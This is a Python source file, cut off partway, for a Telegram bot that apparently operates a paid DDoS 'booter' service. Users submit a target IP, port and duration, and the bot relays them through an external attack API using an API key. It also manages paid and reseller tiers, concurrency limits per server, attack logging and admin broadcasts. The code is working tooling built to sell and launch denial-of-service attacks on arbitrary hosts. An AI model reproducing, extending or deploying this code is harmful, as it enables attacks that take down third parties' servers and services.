import asyncio
import logging
import random
import string
import re
import time
import psutil
import platform
from datetime import datetime, timedelta, timezone
from typing import Dict, Optional, List
import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackContext,
    ContextTypes,
    CallbackQueryHandler
)
import pymongo
from pymongo import MongoClient, ASCENDING, DESCENDING
from functools import wraps
import os
import sys
from dotenv import load_dotenv

# Suppress httpx and telegram logging
logging.getLogger("httpx").setLevel(logging.WARNING)
logging.getLogger("telegram").setLevel(logging.WARNING)
logging.getLogger("urllib3").setLevel(logging.WARNING)

# Load environment variables from .env file
load_dotenv()

# Configure logging - only errors and critical
logging.basicConfig(
    format='%(asctime)s - %(levelname)s - %(message)s',
    level=logging.ERROR
)
logger = logging.getLogger(__name__)

# Bot start time for uptime tracking
BOT_START_TIME = time.time()

# ================= CONFIGURATION FROM .env =================
BOT_TOKEN = os.getenv("BOT_TOKEN")
MONGO_URI = os.getenv("MONGODB_URI")
DATABASE_NAME = os.getenv("DATABASE_NAME", "myDB")
API_URL = os.getenv("API_URL")
API_KEY = os.getenv("API_KEY")
ADMIN_USER_ID = int(os.getenv("ADMIN_USER_ID", "8633651611"))

# Channel/Group requirements - Now stored in database, can be added via bot
REQUIRED_CHANNELS = []  # Will be loaded from database

# Blocked ports (default)
DEFAULT_BLOCKED_PORTS = {8700, 20000, 8080, 80, 443, 17500, 9031, 20002, 20001}
BLOCKED_PORTS = set(DEFAULT_BLOCKED_PORTS)

# Blocked IPs
BLOCKED_IPS = set()

MIN_PORT = 1
MAX_PORT = 65535

# Attack duration limits
GROUP_USER_MAX_DURATION = 120
PAID_USER_MAX_DURATION = 300
MIN_DURATION = 10

# Concurrent attack limits
DEFAULT_ADMIN_MAX_CONCURRENT = 2
DEFAULT_PAID_USER_MAX_CONCURRENT = 1
DEFAULT_GROUP_USER_MAX_CONCURRENT = 1
DEFAULT_MAX_GLOBAL_ATTACKS = 2

ADMIN_MAX_CONCURRENT = DEFAULT_ADMIN_MAX_CONCURRENT
PAID_USER_MAX_CONCURRENT = DEFAULT_PAID_USER_MAX_CONCURRENT
GROUP_USER_MAX_CONCURRENT = DEFAULT_GROUP_USER_MAX_CONCURRENT
MAX_GLOBAL_ATTACKS = DEFAULT_MAX_GLOBAL_ATTACKS

# Resellers list
resellers = set()

# Track active attacks
active_attacks = {}

# Track server usage - NOW 2 SERVERS ONLY
AVAILABLE_SERVERS = ["𝗦𝗲𝗿𝘃𝗲𝗿 1", "𝗦𝗲𝗿𝘃𝗲𝗿 2"]

server_usage = {
    "𝗦𝗲𝗿𝘃𝗲𝗿 1": {"busy": False, "user_id": None, "end_time": 0, "attack_id": None},
    "𝗦𝗲𝗿𝘃𝗲𝗿 2": {"busy": False, "user_id": None, "end_time": 0, "attack_id": None}
}

# Group concurrent settings
group_concurrent_settings = {}

# Attack counter
attack_counter = 0

# Maintenance mode
maintenance_mode = False

# Banned users
banned_users = set()

# ================= DATABASE CONNECTION =================
client = MongoClient(MONGO_URI)
db = client[DATABASE_NAME]
users_collection = db['RAJ']
groups_collection = db['approved_groups']
redeem_codes_collection = db['redeem_codes0']
attacks_collection = db['attack_logs']
resellers_collection = db['resellers']
blocked_ips_collection = db['blocked_ips']
blocked_ports_collection = db['blocked_ports']
settings_collection = db['bot_settings']
banned_users_collection = db['banned_users']
all_chats_collection = db['all_chats']
required_channels_collection = db['required_channels']

# Load required channels from database
def load_required_channels():
    global REQUIRED_CHANNELS
    REQUIRED_CHANNELS = []
    try:
        for channel in required_channels_collection.find():
            REQUIRED_CHANNELS.append(channel.get('channel_id'))
    except:
        pass
    return REQUIRED_CHANNELS

# Load banned users
try:
    for banned in banned_users_collection.find():
        banned_users.add(banned.get('user_id'))
except:
    pass

# Load maintenance mode
try:
    setting = settings_collection.find_one({"key": "maintenance_mode"})
    if setting:
        maintenance_mode = setting.get('value', False)
except:
    pass

# Load blocked IPs
try:
    for ip_doc in blocked_ips_collection.find():
        BLOCKED_IPS.add(ip_doc.get('ip'))
except:
    pass

# Load blocked ports
try:
    for port_doc in blocked_ports_collection.find():
        BLOCKED_PORTS.add(port_doc.get('port'))
except:
    pass

# Load resellers
try:
    for reseller in resellers_collection.find():
        resellers.add(reseller.get('user_id'))
except:
    pass

# Load group concurrent settings
try:
    for group in groups_collection.find():
        if group.get('max_concurrent'):
            group_concurrent_settings[group['group_id']] = {
                "max_concurrent": group.get('max_concurrent', 1),
                "paid_concurrent": group.get('paid_concurrent', 4)
            }
except:
    pass

# Load required channels
load_required_channels()

# ================= HELPER FUNCTIONS =================
def get_current_time():
    return datetime.now(timezone.utc)

def get_uptime():
    elapsed = time.time() - BOT_START_TIME
    days = int(elapsed // 86400)
    hours = int((elapsed % 86400) // 3600)
    minutes = int((elapsed % 3600) // 60)
    seconds = int(elapsed % 60)
    
    if days > 0:
        return f"{days}d {hours}h {minutes}m"
    elif hours > 0:
        return f"{hours}h {minutes}m {seconds}s"
    elif minutes > 0:
        return f"{minutes}m {seconds}s"
    else:
        return f"{seconds}s"

def get_system_stats():
    try:
        cpu_percent = psutil.cpu_percent(interval=0.5)
        ram_percent = psutil.virtual_memory().percent
        return cpu_percent, ram_percent
    except:
        return 0, 0

def is_port_blocked(port: int) -> bool:
    return port in BLOCKED_PORTS

def get_blocked_ports_list() -> str:
    return ", ".join(str(port) for port in sorted(BLOCKED_PORTS))

def is_ip_blocked(ip: str) -> bool:
    return ip in BLOCKED_IPS

def get_blocked_ips_list() -> str:
    if not BLOCKED_IPS:
        return "𝗡𝗼 𝗯𝗹𝗼𝗰𝗸𝗲𝗱 𝗜𝗣𝘀"
    return "\n".join([f"• `{ip}`" for ip in sorted(BLOCKED_IPS)])

def is_user_banned(user_id: int) -> bool:
    return user_id in banned_users

def is_maintenance_mode() -> bool:
    return maintenance_mode

def is_paid_user(user_id: int) -> bool:
    if user_id == ADMIN_USER_ID:
        return True
    user = users_collection.find_one({"user_id": user_id})
    if user:
        expiry_date = user.get('expiry_date')
        if expiry_date:
            if expiry_date.tzinfo is None:
                expiry_date = expiry_date.replace(tzinfo=timezone.utc)
            if expiry_date > get_current_time():
                return True
    return False

def is_reseller(user_id: int) -> bool:
    return user_id in resellers or user_id == ADMIN_USER_ID

def get_user_max_concurrent(user_id: int, chat_id: int = None) -> int:
    if user_id == ADMIN_USER_ID:
        return ADMIN_MAX_CONCURRENT
    
    if chat_id and chat_id < 0:
        group_settings = group_concurrent_settings.get(chat_id, {})
        if is_paid_user(user_id):
            return group_settings.get("paid_concurrent", PAID_USER_MAX_CONCURRENT)
        else:
            return group_settings.get("max_concurrent", GROUP_USER_MAX_CONCURRENT)
    
    if is_paid_user(user_id):
        return PAID_USER_MAX_CONCURRENT
    return GROUP_USER_MAX_CONCURRENT

async def get_group_max_duration(chat_id: int) -> int:
    group = groups_collection.find_one({"group_id": chat_id})
    if group and group.get('max_duration'):
        return group.get('max_duration')
    return GROUP_USER_MAX_DURATION

async def set_group_max_duration(chat_id: int, duration: int) -> bool:
    result = groups_collection.update_one(
        {"group_id": chat_id},
        {"$set": {"max_duration": duration}}
    )
    return result.modified_count > 0

async def set_group_concurrent(chat_id: int, max_concurrent: int, paid_concurrent: int = None) -> bool:
    update_data = {"max_concurrent": max_concurrent}
    if paid_concurrent is not None:
        update_data["paid_concurrent"] = paid_concurrent
    
    result = groups_collection.update_one(
        {"group_id": chat_id},
        {"$set": update_data}
    )
    
    group_concurrent_settings[chat_id] = {
        "max_concurrent": max_concurrent,
        "paid_concurrent": paid_concurrent if paid_concurrent else max_concurrent
    }
    
    return result.modified_count > 0

async def update_server_status():
    current_time = get_current_time().timestamp()
    
    for server_name in AVAILABLE_SERVERS:
        if server_usage[server_name]["busy"] and server_usage[server_name]["end_time"] <= current_time:
            server_usage[server_name]["busy"] = False
            server_usage[server_name]["user_id"] = None
            server_usage[server_name]["end_time"] = 0
            server_usage[server_name]["attack_id"] = None

async def assign_server(user_id: int, duration: int, attack_id: int) -> str:
    await update_server_status()
    current_time = get_current_time().timestamp()
    end_time = current_time + duration
    
    for server_name in AVAILABLE_SERVERS:
        if not server_usage[server_name]["busy"]:
            server_usage[server_name]["busy"] = True
            server_usage[server_name]["user_id"] = user_id
            server_usage[server_name]["end_time"] = end_time
            server_usage[server_name]["attack_id"] = attack_id
            return server_name
    
    return None

async def free_server(server_name: str, attack_id: int):
    if server_name in server_usage:
        if server_usage[server_name]["attack_id"] == attack_id:
            server_usage[server_name]["busy"] = False
            server_usage[server_name]["user_id"] = None
            server_usage[server_name]["end_time"] = 0
            server_usage[server_name]["attack_id"] = None

async def get_user_active_attack_count(user_id: int) -> int:
    current_time = get_current_time().timestamp()
    count = 0
    for server_name, usage in server_usage.items():
        if usage["user_id"] == user_id and usage["busy"] and usage["end_time"] > current_time:
            count += 1
    return count

async def add_user_attack(user_id: int, attack_id: int, end_time: float, server_name: str, chat_id: int, message_id: int):
    if user_id not in active_attacks:
        active_attacks[user_id] = []
    active_attacks[user_id].append({
        'attack_id': attack_id,
        'end_time': end_time,
        'server': server_name,
        'chat_id': chat_id,
        'message_id': message_id
    })

async def remove_user_attack(user_id: int, attack_id: int):
    if user_id in active_attacks:
        active_attacks[user_id] = [a for a in active_attacks[user_id] if a['attack_id'] != attack_id]
        if len(active_attacks[user_id]) == 0:
            del active_attacks[user_id]

async def is_user_has_active_attack(user_id: int, chat_id: int = None) -> bool:
    count = await get_user_active_attack_count(user_id)
    max_concurrent = get_user_max_concurrent(user_id, chat_id)
    return count >= max_concurrent

async def get_total_active_attacks() -> int:
    current_time = get_current_time().timestamp()
    total = 0
    for server_name, usage in server_usage.items():
        if usage["busy"] and usage["end_time"] > current_time:
            total += 1
    return total

async def is_global_attack_limit_reached() -> bool:
    total_active = await get_total_active_attacks()
    return total_active >= MAX_GLOBAL_ATTACKS

def get_remaining_time(user_id: int) -> int:
    if user_id not in active_attacks:
        return 0
    
    current_time = get_current_time().timestamp()
    min_end_time = None
    
    for attack in active_attacks[user_id]:
        if min_end_time is None or attack['end_time'] < min_end_time:
            min_end_time = attack['end_time']
    
    if min_end_time:
        return max(0, int(min_end_time - current_time))
    return 0

def get_user_active_count_text(user_id: int, chat_id: int = None) -> str:
    current_time = get_current_time().timestamp()
    count = 0
    if user_id in active_attacks:
        for attack in active_attacks[user_id]:
            if attack['end_time'] > current_time:
                count += 1
    max_concurrent = get_user_max_concurrent(user_id, chat_id)
    if count > 0:
        return f"⚠️ 𝗔𝗰𝘁𝗶𝘃𝗲 𝗔𝘁𝘁𝗮𝗰𝗸𝘀: {count}/{max_concurrent}"
    return f"⚠️ 𝗔𝗰𝘁𝗶𝘃𝗲 𝗔𝘁𝘁𝗮𝗰𝗸𝘀: 0/{max_concurrent}"

def get_server_status_text(assigned_server: str = None) -> str:
    current_time = get_current_time().timestamp()
    
    total_active = 0
    for server_name, usage in server_usage.items():
        if usage["busy"] and usage["end_time"] > current_time:
            total_active += 1
    
    status_lines = []
    for server_name in AVAILABLE_SERVERS:
        if server_usage[server_name]["busy"] and server_usage[server_name]["end_time"] > current_time:
            if assigned_server == server_name:
                status_lines.append(f"├ {server_name}: 🟡 𝗔𝘀𝘀𝗶𝗴𝗻𝗲𝗱")
            else:
                status_lines.append(f"├ {server_name}: 🔴 𝗕𝘂𝘀𝘆")
        else:
            if assigned_server == server_name:
                status_lines.append(f"├ {server_name}: 🟡 𝗔𝘀𝘀𝗶𝗴𝗻𝗲𝗱")
            else:
                status_lines.append(f"├ {server_name}: 🟢 𝗙𝗿𝗲𝗲")
    
    max_len = max(len(line) for line in status_lines) if status_lines else 40
    border = "┌" + "─" * (max_len - 2) + "┐"
    bottom_border = "└" + "─" * (max_len - 2) + "┘"
    
    return (
        f"📡 𝗦𝗲𝗿𝘃𝗲𝗿 𝗦𝘁𝗮𝘁𝘂𝘀:\n"
        f"{border}\n"
        + "\n".join(status_lines) + f"\n"
        f"├─────────────────┤\n"
        f"├ 📊 𝗔𝗰𝘁𝗶𝘃𝗲: {total_active}/{MAX_GLOBAL_ATTACKS}\n"
        f"{bottom_border}"
    )

# ================= CHANNEL CHECK FUNCTION (REMOVED - NO CHANNEL REQUIREMENT) =================
async def check_channel_membership(context: CallbackContext, user_id: int) -> tuple:
    # No channel requirements - always return True
    return True, []

def get_required_channels_text() -> str:
    return ""

async def send_channel_required_message(context: CallbackContext, chat_id: int, user_id: int):
    # This function is now disabled - no channel requirements
    pass

async def check_join_callback(update: Update, context: CallbackContext):
    # This function is now disabled - no channel requirements
    query = update.callback_query
    await query.answer()
    await query.edit_message_text("✅ 𝗩𝗲𝗿𝗶𝗳𝗶𝗰𝗮𝘁𝗶𝗼𝗻 𝗦𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹!")

# ================= CHANNEL MANAGEMENT COMMANDS =================
async def add_channel_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝗮𝗱𝗱 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /addchannel <channel_id or @username>\n\n"
                 "𝗘𝘅𝗮𝗺𝗽𝗹𝗲𝘀:\n"
                 "/addchannel @RAJ_ALONE\n"
                 "/addchannel -1001234567890"
        )
        return

    channel_id = context.args[0]
    
    # Check if already exists
    existing = required_channels_collection.find_one({"channel_id": channel_id})
    if existing:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗖𝗵𝗮𝗻𝗻𝗲𝗹 `{channel_id}` 𝗶𝘀 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗶𝗻 𝘁𝗵𝗲 𝗹𝗶𝘀𝘁!", parse_mode='Markdown')
        return
    
    # Add to database
    required_channels_collection.insert_one({
        "channel_id": channel_id,
        "added_by": user_id,
        "added_at": get_current_time()
    })
    
    # Reload channels
    load_required_channels()
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id,
        text=f"✅ 𝗖𝗵𝗮𝗻𝗻𝗲𝗹 `{channel_id}` 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗮𝗱𝗱𝗲𝗱 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!\n\n📢 𝗨𝘀𝗲𝗿𝘀 𝘄𝗶𝗹𝗹 𝗻𝗼𝘄 𝗯𝗲 𝗿𝗲𝗾𝘂𝗶𝗿𝗲𝗱 𝘁𝗼 𝗷𝗼𝗶𝗻 𝘁𝗵𝗶𝘀 𝗰𝗵𝗮𝗻𝗻𝗲𝗹.",
        parse_mode='Markdown'
    )

async def remove_channel_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝗿𝗲𝗺𝗼𝘃𝗲 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /removechannel <channel_id or @username>\n\n"
                 "𝗘𝘅𝗮𝗺𝗽𝗹𝗲𝘀:\n"
                 "/removechannel @RAJ_ALONE\n"
                 "/removechannel -1001234567890"
        )
        return

    channel_id = context.args[0]
    
    # Check if exists
    existing = required_channels_collection.find_one({"channel_id": channel_id})
    if not existing:
        await context.bot.send_message(chat_id=update.effective_chat.id, text=f"⚠️ 𝗖𝗵𝗮𝗻𝗻𝗲𝗹 `{channel_id}` 𝗻𝗼𝘁 𝗳𝗼𝘂𝗻𝗱 𝗶𝗻 𝘁𝗵𝗲 𝗹𝗶𝘀𝘁!", parse_mode='Markdown')
        return
    
    # Remove from database
    required_channels_collection.delete_one({"channel_id": channel_id})
    
    # Reload channels
    load_required_channels()
    
    await context.bot.send_message(
        chat_id=update.effective_chat.id,
        text=f"✅ 𝗖𝗵𝗮𝗻𝗻𝗲𝗹 `{channel_id}` 𝗵𝗮𝘀 𝗯𝗲𝗲𝗻 𝗿𝗲𝗺𝗼𝘃𝗲𝗱 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆!",
        parse_mode='Markdown'
    )

async def list_channels_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘃𝗶𝗲𝘄 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀!")
        return

    channels = list(required_channels_collection.find())
    
    if not channels:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="📭 𝗡𝗼 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝗶𝗻 𝘁𝗵𝗲 𝗿𝗲𝗾𝘂𝗶𝗿𝗲𝗺𝗲𝗻𝘁 𝗹𝗶𝘀𝘁.\n\n💡 𝗨𝘀𝗲 /addchannel 𝘁𝗼 𝗮𝗱𝗱 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀."
        )
        return
    
    message = "📢 𝗥𝗲𝗾𝘂𝗶𝗿𝗲𝗱 𝗖𝗵𝗮𝗻𝗻𝗲𝗹𝘀:\n\n"
    for idx, channel in enumerate(channels, 1):
        channel_id = channel.get('channel_id')
        added_at = channel.get('added_at')
        if added_at:
            added_str = added_at.strftime('%Y-%m-%d')
        else:
            added_str = 'Unknown'
        message += f"{idx}. `{channel_id}`\n   📅 𝗔𝗱𝗱𝗲𝗱: {added_str}\n\n"
    
    message += f"📊 𝗧𝗼𝘁𝗮𝗹: {len(channels)} 𝗰𝗵𝗮𝗻𝗻𝗲𝗹(𝘀)"
    
    await context.bot.send_message(chat_id=update.effective_chat.id, text=message, parse_mode='Markdown')

# ================= USER MANAGEMENT =================
async def can_use_bot(user_id: int, chat_id: int = None) -> tuple:
    if is_user_banned(user_id):
        return False, "user_banned"
    
    if is_maintenance_mode() and user_id != ADMIN_USER_ID:
        return False, "maintenance_mode"
    
    if user_id == ADMIN_USER_ID:
        return True, None
    
    if is_paid_user(user_id):
        return True, None
    
    if chat_id is not None and chat_id < 0:
        if await is_group_approved(chat_id):
            return True, None
        else:
            return False, "group_not_approved"
    else:
        return False, "private_not_allowed"

async def is_group_approved(chat_id: int) -> bool:
    group = groups_collection.find_one({"group_id": chat_id})
    return group is not None

async def save_chat(chat_id: int, chat_type: str, chat_title: str = None):
    all_chats_collection.update_one(
        {"chat_id": chat_id},
        {"$set": {
            "chat_type": chat_type,
            "chat_title": chat_title,
            "last_active": get_current_time()
        }},
        upsert=True
    )

# ================= API FUNCTIONS =================
def log_attack(user_id: int, ip: str, port: int, duration: int, status: str, response: str = None):
    attack_data = {
        "user_id": user_id,
        "ip": ip,
        "port": port,
        "duration": duration,
        "status": status,
        "response": response[:500] if response else None,
        "timestamp": get_current_time()
    }
    attacks_collection.insert_one(attack_data)
    users_collection.update_one(
        {"user_id": user_id},
        {"$inc": {"total_attacks": 1}},
        upsert=True
    )

async def launch_attack_once(ip: str, port: int, duration: int) -> Dict:
    try:
        url = f"{API_URL}/api/attack"
        params = {
            "api_key": API_KEY,
            "target": ip,
            "port": port,
            "time": duration,
            "concurrent": 1
        }
        
        response = requests.get(url, params=params, timeout=30)
        
        if response.status_code == 200:
            response_text = response.text.lower()
            if "attack launched" in response_text or "attack is now running" in response_text or "success" in response_text or "running" in response_text:
                return {"success": True, "message": response.text, "response_text": response.text}
            else:
                return {"success": False, "error": response.text[:200], "code": response.status_code}
        else:
            return {"success": False, "error": f"𝗔𝗣𝗜 𝗘𝗿𝗿𝗼𝗿: {response.status_code}", "code": response.status_code}
            
    except requests.exceptions.Timeout:
        return {"success": False, "error": "𝗥𝗲𝗾𝘂𝗲𝘀𝘁 𝘁𝗶𝗺𝗲𝗼𝘂𝘁 - 𝗔𝗣𝗜 𝗻𝗼𝘁 𝗿𝗲𝘀𝗽𝗼𝗻𝗱𝗶𝗻𝗴", "code": 408}
    except requests.exceptions.ConnectionError:
        return {"success": False, "error": "𝗖𝗼𝗻𝗻𝗲𝗰𝘁𝗶𝗼𝗻 𝗲𝗿𝗿𝗼𝗿 - 𝗔𝗣𝗜 𝗶𝘀 𝗱𝗼𝘄𝗻", "code": 503}
    except Exception as e:
        return {"success": False, "error": str(e), "code": 500}

async def attack_progress_message(context: CallbackContext, chat_id: int, user_id: int, ip: str, port: int, duration: int, message_id: int, user_info: dict, assigned_server: str, attack_id: int):
    start_time = get_current_time().timestamp()
    update_interval = max(3, duration // 10)
    last_percent = 0
    
    while True:
        await asyncio.sleep(update_interval)
        
        current_time = get_current_time().timestamp()
        if assigned_server in server_usage:
            if server_usage[assigned_server]["attack_id"] != attack_id:
                break
        
        elapsed = current_time - start_time
        if elapsed >= duration:
            break
            
        percent = min(100, int((elapsed / duration) * 100))
        
        if percent == last_percent:
            continue
        last_percent = percent
        
        filled_blocks = percent // 10
        empty_blocks = 10 - filled_blocks
        progress_bar = "█" * filled_blocks + "░" * empty_blocks
        remaining = max(0, int(duration - elapsed))
        
        server_status_text = get_server_status_text(assigned_server)
        
        text = (
            f"🔥 𝗔𝘁𝘁𝗮𝗰𝗸 𝗜𝗻 𝗣𝗿𝗼𝗴𝗿𝗲𝘀𝘀 🔥\n\n"
            f"𝗨𝘀𝗲𝗿: {user_info.get('mention', 'Unknown')}\n"
            f"𝗧𝗮𝗿𝗴𝗲𝘁: {ip}:{port}\n"
            f"𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻: {duration}s\n"
            f"𝗣𝗿𝗼𝗴𝗿𝗲𝘀𝘀: [{progress_bar}] {percent}%\n"
            f"𝗧𝗶𝗺𝗲 𝗥𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴: {remaining}s\n\n"
            f"{server_status_text}\n\n"
            f"💀 𝗔𝘁𝘁𝗮𝗰𝗸 𝗿𝘂𝗻𝗻𝗶𝗻𝗴... 𝗪𝗮𝗶𝘁!"
        )
        
        try:
            await context.bot.edit_message_text(
                chat_id=chat_id,
                message_id=message_id,
                text=text
            )
        except:
            pass
    
    await free_server(assigned_server, attack_id)
    await remove_user_attack(user_id, attack_id)
    
    server_status_text = get_server_status_text()
    
    final_text = (
        f"✅ 𝗔𝘁𝘁𝗮𝗰𝗸 𝗖𝗼𝗺𝗽𝗹𝗲𝘁𝗲𝗱! ✅\n"
        f"𝗧𝗵𝗮𝗻𝗸 𝘆𝗼𝘂 𝗳𝗼𝗿 𝘂𝘀𝗶𝗻𝗴 𝗼𝘂𝗿 𝘀𝗲𝗿𝘃𝗶𝗰𝗲!\n\n"
        f"{server_status_text}\n\n"
        f"📞 𝗦𝗲𝗻𝗱 𝗳𝗲𝗲𝗱𝗯𝗮𝗰𝗸: @TEAMHARSH09"
    )
    try:
        await context.bot.edit_message_text(
            chat_id=chat_id,
            message_id=message_id,
            text=final_text
        )
    except:
        pass

def parse_time(time_str: str) -> int:
    time_str = time_str.lower().strip()
    
    if time_str.endswith('h'):
        return int(time_str[:-1]) * 3600
    elif time_str.endswith('m'):
        return int(time_str[:-1]) * 60
    elif time_str.endswith('d'):
        return int(time_str[:-1]) * 86400
    elif time_str.endswith('s'):
        return int(time_str[:-1])
    else:
        return int(time_str) * 86400

def format_time(seconds: int) -> str:
    if seconds >= 86400:
        days = seconds // 86400
        return f"{days}d"
    elif seconds >= 3600:
        hours = seconds // 3600
        return f"{hours}h"
    elif seconds >= 60:
        minutes = seconds // 60
        return f"{minutes}m"
    else:
        return f"{seconds}s"

# ================= MAINTENANCE MODE =================
async def maintenance_command(update: Update, context: CallbackContext):
    global maintenance_mode
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘂𝘀𝗲 𝘁𝗵𝗶𝘀!")
        return

    if len(context.args) != 1:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /maintenance <enable/disable>\n\n"
                 "𝗘𝘅𝗮𝗺𝗽𝗹𝗲𝘀:\n"
                 "/maintenance enable - 𝗧𝘂𝗿𝗻 𝗼𝗻 𝗺𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲 𝗺𝗼𝗱𝗲\n"
                 "/maintenance disable - 𝗧𝘂𝗿𝗻 𝗼𝗳𝗳 𝗺𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲 𝗺𝗼𝗱𝗲"
        )
        return

    action = context.args[0].lower()
    
    if action == "enable":
        maintenance_mode = True
        settings_collection.update_one(
            {"key": "maintenance_mode"},
            {"$set": {"value": True}},
            upsert=True
        )
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="🔧 𝗠𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲 𝗠𝗼𝗱𝗲 𝗘𝗻𝗮𝗯𝗹𝗲𝗱!\n\n✅ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁 𝗻𝗼𝘄.\n❌ 𝗔𝗹𝗹 𝗼𝘁𝗵𝗲𝗿 𝘂𝘀𝗲𝗿𝘀 𝘄𝗶𝗹𝗹 𝘀𝗲𝗲 𝗺𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲 𝗺𝗲𝘀𝘀𝗮𝗴𝗲.\n🔧 𝗨𝘀𝗲 /maintenance disable 𝘁𝗼 𝘁𝘂𝗿𝗻 𝗼𝗳𝗳."
        )
    elif action == "disable":
        maintenance_mode = False
        settings_collection.update_one(
            {"key": "maintenance_mode"},
            {"$set": {"value": False}},
            upsert=True
        )
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="✅ 𝗠𝗮𝗶𝗻𝘁𝗲𝗻𝗮𝗻𝗰𝗲 𝗠𝗼𝗱𝗲 𝗗𝗶𝘀𝗮𝗯𝗹𝗲𝗱!\n\n🎉 𝗕𝗼𝘁 𝗶𝘀 𝗻𝗼𝘄 𝗯𝗮𝗰𝗸 𝘁𝗼 𝗻𝗼𝗿𝗺𝗮𝗹 𝗼𝗽𝗲𝗿𝗮𝘁𝗶𝗼𝗻.\n👥 𝗔𝗹𝗹 𝘂𝘀𝗲𝗿𝘀 𝗰𝗮𝗻 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁 𝗮𝗴𝗮𝗶𝗻."
        )
    else:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="❌ 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗮𝗰𝘁𝗶𝗼𝗻! 𝗨𝘀𝗲 'enable' 𝗼𝗿 'disable'"
        )

# ================= BROADCAST =================
async def broadcast_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_USER_ID:
        await context.bot.send_message(chat_id=update.effective_chat.id, text="❌ 𝗢𝗻𝗹𝘆 𝗮𝗱𝗺𝗶𝗻 𝗰𝗮𝗻 𝘂𝘀𝗲 𝘁𝗵𝗶𝘀!")
        return

    if len(context.args) < 1:
        await context.bot.send_message(
            chat_id=update.effective_chat.id,
            text="⚠️ 𝗨𝘀𝗮𝗴𝗲: /broadcast <message>\n\n📢 𝗧𝗵𝗶𝘀 𝘄𝗶𝗹𝗹 𝘀𝗲𝗻𝗱 𝗺𝗲𝘀𝘀𝗮𝗴𝗲 𝘁𝗼 𝗮𝗹𝗹 𝗴𝗿𝗼𝘂𝗽𝘀 𝗮𝗻𝗱 𝗽𝗿𝗶𝘃𝗮𝘁𝗲 𝗰𝗵𝗮𝘁𝘀 𝘄𝗵𝗲𝗿𝗲 𝗯𝗼𝘁 𝗶𝘀 𝗽𝗿𝗲𝘀𝗲𝗻𝘁."
        )
        return

    message_text = ' '.join(context.args)
    status_msg = await context.bot.send_message(chat_id=update.effective_chat.id, text="📢 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁𝗶𝗻𝗴 𝘁𝗼 𝗮𝗹𝗹 𝗰𝗵𝗮𝘁𝘀...")
    
    all_chats = all_chats_collection.find()
    
    success_count = 0
    fail_count = 0
    
    for chat in all_chats:
        chat_id = chat.get('chat_id')
        try:
            await context.bot.send_message(
                chat_id=chat_id,
                text=f"📢 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗠𝗲𝘀𝘀𝗮𝗴𝗲\n\n{message_text}"
            )
            success_count += 1
            await asyncio.sleep(0.05)
        except Exception as e:
            fail_count += 1
            logger.error(f"Failed to send to {chat_id}: {e}")
    
    await status_msg.edit_text(
